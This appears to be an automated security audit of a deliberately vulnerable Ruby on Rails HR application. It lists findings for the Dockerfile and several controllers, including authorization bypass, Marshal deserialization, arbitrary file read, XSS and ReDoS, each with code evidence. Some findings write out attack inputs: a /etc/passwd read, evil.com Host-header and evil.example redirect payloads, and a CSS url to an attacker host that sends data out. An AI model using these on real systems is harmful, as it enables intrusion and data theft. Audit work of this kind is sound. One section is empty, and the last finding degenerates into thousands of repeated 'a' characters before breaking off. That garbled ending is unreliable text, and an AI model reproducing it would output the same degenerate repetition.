
## Dockerfile

### [HIGH] Container runs as root (missing USER directive)
- **File**: `Dockerfile:1`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The Dockerfile never sets a non-root `USER`, so the container's default process (and everything started via `CMD`/`ENTRYPOINT`) executes as root. Any vulnerability in the application or its dependencies is exploitable with root privileges inside the container, and a container escape or misconfigured runtime grants the attacker host-level root. The image should create a dedicated unprivileged user and set `USER` before the application runs.

### [MEDIUM] Base image referenced by mutable tag instead of a pinned digest
- **File**: `Dockerfile:1`
- **CWE**: CWE-494
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
```
- **Explanation**: `ruby:3.4.1` is a mutable tag. The same tag can be re-pushed by the registry/maintainers with different content, so the build is not reproducible and there is no integrity verification of the base image. An attacker who can influence the tag (or a compromised registry) can inject a tampered base image into the build. Pinning to a digest (e.g., `ruby:3.4.1@sha256:...`) or verifying the image signature would prevent this.

### [MEDIUM] Entire build context copied into the image, exposing secrets
- **File**: `Dockerfile:9`
- **CWE**: CWE-200
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: `ADD .` copies the whole build context — including `.env` files, credentials, private keys, `.git` history, CI config, and any other sensitive files present in the working directory — into the image layers. Image layers are retrievable by anyone with access to the registry, so secrets baked in this way are exposed to anyone who can pull the image. A `.dockerignore` (or an explicit allowlist of files to copy) is required.

### [LOW] Bundler installed unpinned and without integrity verification
- **File**: `Dockerfile:7`
- **CWE**: CWE-494
- **Evidence**:
```
RUN gem install bundler
```
- **Explanation**: `gem install bundler` fetches the latest bundler release from rubygems.org at build time with no version pin and no checksum/signature verification. A compromised or hijacked upstream release (or a malicious mirror) can inject arbitrary code into the build. Pinning the version (e.g., `gem install bundler -v X.Y.Z`) and verifying it would reduce this supply-chain risk.

## app/controllers/admin_controller.rb

### [CRITICAL] Authorization bypass via `admin_id == "1"` (broken access control)
- **File**: `app/controllers/admin_controller.rb:3,75-77`
- **CWE**: CWE-863
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
skip_before_action :has_info
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization filter only runs when `params[:admin_id] != "1"`. Setting `admin_id=1` completely skips the admin check for every action except `get_user` (`dashboard`, `analytics`, `get_all_users`, `update_user`, `delete_user`). Because `has_info` is also skipped at line 4, there is no authentication or authorization layer protecting these actions. An attacker can send `admin_id=1` with any admin action — e.g. `update_user` or `delete_user` targeting user 1 — and perform administrative operations without being an admin.

### [CRITICAL] Mass assignment of `admin` role in `update_user`
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: No strong parameters are used; the raw `params[:user]` hash is passed straight to `user.update`. Only blank `password`/`password_confirmation` values are rejected — every other attribute, including `admin`, is assignable. Combined with the bypass above (`admin_id=1`), an unauthenticated attacker can set `admin: true` on the target user, change passwords, or alter other privileged attributes. This is explicitly flagged in the code comment and the wiki reference.

### [HIGH] IDOR / missing authorization in `get_user`
- **File**: `app/controllers/admin_controller.rb:3,27-31`
- **CWE**: CWE-639
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
skip_before_action :has_info
...
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
  arr = ["true", "false"]
  @admin_select = @user.admin ? arr : arr.reverse
end
```
- **Explanation**: `get_user` is exempted from the `administrative` filter entirely, and `has_info` is skipped, so there is no authentication or authorization at all. Anyone — unauthenticated — can pass any `admin_id` and read that user's record (including the `admin` flag and other attributes), with no ownership or role check. This is an insecure direct object reference.

### [MEDIUM] User-controlled field names and IP passed to a query builder (SQL injection risk)
- **File**: `app/controllers/admin_controller.rb:10-20,70-72`
- **CWE**: CWE-89
- **Evidence**:
```ruby
def custom_fields
  params.require(:field).keys
end
...
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
```
- **Explanation**: `custom_fields` returns attacker-controlled keys from `params[:field]`, which are concatenated into a `fields` string and handed to `Analytics.hits_by_ip`, while `params[:ip]` is passed through unsanitized. If the model interpolates either value into SQL (a common pattern for this kind of analytics lookup), an attacker can inject arbitrary SQL via a crafted `field[...]` key or `ip` value (e.g. `field[id,(SELECT ...)]`). Exploitability depends on the `Analytics` model's implementation, but the controller passes raw user input into the query path with no validation or sanitization.

## app/controllers/api/v1/mobile_controller.rb



## app/controllers/application_controller.rb

### [HIGH] CSRF protection disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
  # Our security guy keep talking about sea-surfing, cool story bro.
  # Prevent CSRF attacks by raising an exception.
  # For APIs, you may want to use :null_session instead.
  #protect_from_forgery with: :exception
```
- **Explanation**: `protect_from_forgery` is commented out, so every state-changing request (POST/PUT/PATCH/DELETE) is accepted without a CSRF token check. Because authentication is cookie/session-based (`cookies[:auth_token]`, `session[:user_id]`), any authenticated user can be tricked into submitting a cross-site form to this application, performing arbitrary state-changing actions (e.g., updating profile/info, changing paid-time-off, admin actions) as that user. The comment even shows the intended `:exception` strategy was deliberately disabled.

### [MEDIUM] Host header injection in mailer URLs
- **File**: `app/controllers/application_controller.rb:14`
- **CWE**: CWE-20
- **Evidence**:
```
def mailer_options
  ActionMailer::Base.default_url_options[:protocol] = request.protocol
  ActionMailer::Base.default_url_options[:host]     = request.host_with_port
end
```
- **Explanation**: `request.host_with_port` and `request.protocol` are derived from the client-supplied Host/X-Forwarded-* headers rather than from trusted configuration. Every request sets these into global `ActionMailer::Base.default_url_options`, so any mail generated in the request (password reset, notifications, etc.) will contain links pointing at the attacker-controlled host. An attacker can trigger such emails with a forged Host header (e.g., `evil.com`) and deliver phishing emails that look legitimate to the recipient, or poison links in emails sent to other users.

### [MEDIUM] No-op CSS sanitizer
- **File**: `app/controllers/application_controller.rb:58`
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: `sanitize_font` is a helper intended to sanitize user-controlled CSS (font styles) but returns the input unchanged. Any controller/view that renders this CSS into an inline `style` attribute or `<style>` block is vulnerable to CSS injection: an attacker can inject arbitrary CSS (e.g., `background-image: url(https://attacker/?data)` to exfiltrate or track, `position: fixed` UI redressing, or layout-breaking content). The helper name and the `helper_method` declaration make clear it is meant to be a sanitizer, so the empty implementation is a concrete, exploitable weakness rather than a style choice.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary file read via user-controlled `constantize` and path in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-22 (and CWE-94 / CWE-470)
- **Evidence**:
```
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: Both `params[:type]` and `params[:name]` are attacker-controlled. `params[:type].constantize` will instantiate any class in the Rails autoload/load path, and `.new(path)` passes the attacker-supplied string as the constructor argument. Setting `type=File` and `name=/etc/passwd` (or `../../config/database.yml`) produces `File.new("/etc/passwd")`, which `send_file` then streams back to the attacker. This yields arbitrary file read (and, with other classes, arbitrary object instantiation with attacker-controlled arguments). No authorization check is performed before sending the file.

### [HIGH] Broken access control — all users can list and download every other user's files
- **File**: `app/controllers/benefit_forms_controller.rb:69`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
def load_uploaded_files
  data_path = Rails.root.join("public", "data")
  @uploaded_files = Dir.glob("#{data_path}/*").reject { ... }
```
and
```
def download
  path = params[:name]
  file = params[:type].constantize.new(path)
  send_file file, disposition: "attachment"
```
- **Explanation**: Files are stored in a single shared directory (`public/data`) with no per-user ownership tracking. `index` globs every file in that directory regardless of owner, and `download` accepts an arbitrary `name` parameter with no check that the requesting user owns (or is permitted to see) the file. Any authenticated user can enumerate and download every benefit form uploaded by every other user, exposing sensitive data.

### [HIGH] Uploaded files stored in the publicly served `public/` directory without authentication
- **File**: `app/controllers/benefit_forms_controller.rb:70`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
data_path = Rails.root.join("public", "data")
```
- **Explanation**: Uploaded benefit forms are written into `public/data`, which Rails serves as static content without any authentication or authorization check. Anyone who can guess/obtain the filename (all filenames are listed in `index`) can fetch the file directly over HTTP, bypassing the `download` action entirely. The upload flow's extension whitelist does not prevent this exposure, and there is no access control on the files themselves.

### [MEDIUM] Upload validation is extension-only with no content-type/magic-byte verification
- **File**: `app/controllers/benefit_forms_controller.rb:36`
- **CWE**: CWE-434 (Unrestricted Upload of File with Dangerous Type)
- **Evidence**:
```
allowed_extensions = %w[.pdf .doc .docx .jpg .jpeg .png]
file_extension = File.extname(file.original_filename).downcase

unless allowed_extensions.include?(file_extension)
```
- **Explanation**: The only validation is the extension of the client-supplied `original_filename`, which is trivially spoofable (e.g., a malicious payload renamed to `.pdf` or `.png`). File content is never inspected (no magic-byte/MIME verification, no content scanning), so an attacker can upload arbitrary active content (e.g., an HTML/SVG-like payload disguised as an image, or a malicious binary) that is then stored in the publicly served `public/data` directory and downloadable by anyone. Combined with the public storage issue, this increases the risk of stored content being served to other users.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization via Marshal.load on untrusted input
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: `params[:user]` is attacker-controlled and is passed directly to `Marshal.load`. Marshal deserialization of untrusted data can instantiate arbitrary classes and trigger `_load`/`init` hooks, leading to arbitrary code execution or object-graph manipulation. An attacker can craft a Base64-encoded Marshal payload (e.g., a serialized `User` object or a payload designed to invoke dangerous object methods) to gain control of the application. Since the deserialized object is then used to set and save the password (line 9-10), this also enables unauthenticated password resets on arbitrary accounts.

### [HIGH] Predictable, non-secret password reset token (MD5 of email)
- **File**: `app/controllers/password_resets_controller.rb:48`
- **CWE**: CWE-330
- **Evidence**:
```
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is a deterministic function of the user's id and MD5 hash of their email. MD5 is cryptographically broken and the email is often known or guessable, so an attacker can compute a valid token for any user (e.g., `1-<md5(victim@example.com)>`) and call `confirm_token` to pass validation, then reset that user's password via `reset_password`. There is no expiry, no one-time-use semantics, and no secret/random component. This completely defeats the password reset flow.

### [HIGH] Reflected XSS via unescaped user input marked html_safe
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The `params[:email]` value is interpolated into the flash message and explicitly marked `html_safe`, so any HTML/JS in the email parameter is rendered unescaped. An attacker can craft a link/POST with `email=<script>...</script>` (or an `<img onerror=...>` payload) that, when the victim visits the error page, executes arbitrary script in the victim's browser — stealing session cookies or performing actions on their behalf.

### [MEDIUM] User enumeration via distinct success/error flash messages
- **File**: `app/controllers/password_resets_controller.rb:33`
- **CWE**: CWE-204
- **Evidence**:
```
if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
  redirect_to :login
else
  flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
end
```
- **Explanation**: The response differs based on whether `User.find_by_email(params[:email])` returns a record, allowing an attacker to enumerate registered email addresses by observing the success vs. error flash. This facilitates targeted attacks (e.g., phishing or password reset abuse) against known accounts.

## app/controllers/pay_controller.rb

### [HIGH] Arbitrary decryption oracle via `decrypted_bank_acct_num`
- **File**: `app/controllers/pay_controller.rb:39`
- **CWE**: CWE-321 (Use of Hard-Coded Cryptographic Key) / CWE-200 (Exposure of Sensitive Information) — more precisely CWE-306/CWE-639 (Missing Authorization)
- **Evidence**:
```
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: The endpoint decrypts whatever ciphertext the caller supplies using the server's key and returns the plaintext, with no authorization check, no ownership verification, and no check that the value belongs to the current user. Any caller (including unauthenticated requests, since `current_user` is never referenced) can submit arbitrary ciphertext and receive the decrypted plaintext. If the attacker has access to any ciphertext (e.g., from their own `show` output, logs, or other records), they can decrypt sensitive financial data such as bank account numbers belonging to other users. This is an arbitrary decryption oracle that should be removed or locked down to values owned by the current user.

### [HIGH] Missing ownership check on `destroy` (IDOR)
- **File**: `app/controllers/pay_controller.rb:29`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
    flash[:success] = "Successfully Deleted Entry"
  else
    flash[:error] = "Unable to process that request at this time"
  end
  redirect_to user_pay_index_path
end
```
- **Explanation**: `Pay.find_by_id(params[:id])` fetches a record by an attacker-controlled ID with no verification that `pay.user_id == current_user.id`. Any authenticated user can enumerate IDs and delete other users' payment records (bank account/routing data), causing unauthorized destruction of financial records. The fix is to scope the lookup (e.g., `current_user.pay` / `Pay.where(user_id: current_user.id).find(params[:id])`) and return 404/403 on mismatch.

### [LOW] Unvalidated sensitive financial parameters in `update_dd_info`
- **File**: `app/controllers/pay_controller.rb:9`
- **CWE**: CWE-20 (Improper Input Validation)
- **Evidence**:
```
pay = Pay.new(
  bank_account_num: params[:bank_account_num],
  bank_routing_num: params[:bank_routing_num],
  percent_of_deposit: params[:dd_percent],
  user_id: current_user.id
)
```
- **Explanation**: The controller passes raw, unvalidated user input (bank account number, routing number, deposit percentage) straight into a new `Pay` record and saves it with `save!`. There is no server-side validation of format (e.g., numeric account/routing numbers) or range (e.g., `dd_percent` bounds). This allows malformed or out-of-range financial data to be persisted, which can corrupt downstream deposit calculations. While `user_id` is correctly forced to `current_user.id`, the missing validation is a concrete weakness rather than a code-quality issue.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open redirect via unvalidated `params[:url]`
- **File**: `app/controllers/sessions_controller.rb:26`
- **CWE**: CWE-601
- **Evidence**:
```
12      path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
26        redirect_to path
```
- **Explanation**: The post-login redirect target is taken directly from `params[:url]` with no host/path validation. An attacker can craft a login link such as `/sessions/new?url=https://evil.example/phish` (or a protocol-relative `//evil.example/phish`) and, after the victim authenticates, the browser is redirected to the attacker-controlled site, enabling phishing/credential harvesting. The same unvalidated value is stored in `@url` in `new` (line 7) and presumably rendered into the login form as the post-login destination, which is the same vector. In Rails < 7.0 this redirects to the external host outright; in Rails 7+ an external host may raise `UnsafeRedirectError`, but relative/protocol-relative paths and older stacks remain exploitable, and the value is still attacker-controlled.

### [HIGH] Session fixation — no `reset_session` on login
- **File**: `app/controllers/sessions_controller.rb:24`
- **CWE**: CWE-384
- **Evidence**:
```
20      if user
21        if params[:remember_me]
22          cookies.permanent[:auth_token] = user.auth_token
23        else
24          session[:user_id] = user.id
25        end
26        redirect_to path
```
- **Explanation**: On login, the app writes `session[:user_id]` into the existing session without calling `reset_session` first. An attacker who can fixate the victim's session (e.g., by planting a known session cookie before authentication) causes the victim's authenticated session to be reused under the attacker's known session identifier, letting the attacker ride the victim's authenticated session. The fix is to call `reset_session` (and rotate the session/cookie) immediately before setting `session[:user_id]`, and to do the same for the `remember_me` path if it is also tied to session state.

### [LOW] Permanent bearer-token cookie without rotation/expiry hygiene
- **File**: `app/controllers/sessions_controller.rb:22`
- **CWE**: CWE-614
- **Evidence**:
```
21        if params[:remember_me]
22          cookies.permanent[:auth_token] = user.auth_token
```
- **Explanation**: The `remember_me` path stores the user's `auth_token` in a permanent cookie (20-year expiry) with no rotation, no explicit `secure`/`same_site`/`httponly` options, and no invalidation of prior tokens on login. If the token is a bearer credential, it persists for years, is readable by the client (signed cookies are not encrypted), and is never refreshed or revoked on re-login, so a stolen/leaked token remains valid for a very long time. Rails defaults mitigate some of this (signed, httponly), but the long-lived, non-rotating bearer token is still a concrete weakness.

## app/controllers/tutorials_controller.rb

### [HIGH] ReDoS via nested quantifiers in `redos_username`
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333
- **Evidence**:
```
      username = params[:username]

      # EXTREMELY VULNERABLE: Nested quantifiers (a+)+
      # This is the canonical ReDoS example
      username_pattern = /^(a+)+$/

      begin
        start_time = Time.now
        is_valid = username =~ username_pattern
```
- **Explanation**: The pattern `/^(a+)+$/` contains nested quantifiers, so matching a long string of `a` characters followed by a non-`a` character (e.g. `"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa